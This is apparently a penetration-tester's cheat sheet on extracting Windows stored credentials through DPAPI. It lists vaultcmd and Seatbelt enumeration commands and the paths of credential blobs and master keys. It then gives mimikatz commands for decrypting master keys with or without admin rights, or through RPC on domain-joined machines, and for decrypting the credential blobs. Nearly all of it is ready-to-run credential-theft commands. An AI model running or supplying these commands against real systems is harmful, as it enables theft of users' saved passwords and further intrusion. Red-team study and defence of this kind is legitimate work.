# Identifying credentials

## Windows vaultcmd

```
vaultcmd /list
vaultcmd /listcreds:"<vault name>" /all
```

## Seatbelt

```
Seatbelt.exe WindowsVault
Seatbelt.exe WindowsCredentialFiles
```

## Mimikatz

```
mimikatz vault::list
```

# Credential locations

Encrypted credentials are stored in:

```
C:\Users\<username>\AppData\Local\Microsoft\Credentials
```

Credentials stored by scheduled tasks are stored in (requires admin to access):

```
C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\
```

# Master Key

The master key is represented by a GUID stored in:

```
C:\Users\<username>\AppData\Roaming\Microsoft\Protect\<SID>
```

# Decrypt master key 

## Mimikatz

- Needs local admin access, look out for the GUID representing the key. 

```
mimikatz !sekurlsa::dpapi
```

- Doesn't need local admin but needs the user's credential

```
mimikatz dpapi::masterkey /in:"C:\Users\<username>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /sid:<SID> /password:<password> /protected
```

- Doesn't need local admin, and doesn't need the password but you need to be on an AD joined machine and the command is executed in the context of the key owner. 

```
mimikatz dpapi::masterkey /in:"C:\Users\<username>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID>" /rpc
```


# Decrypt credential blob

```
mimikatz dpapi::cred /in:"C:\Users\<username>\AppData\Local\Microsoft\Credentials\<GUID> /masterkey:<masterkey>
mimikatz dpapi::cred /in:"C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\<GUID>" /masterkey:<masterkey>
```

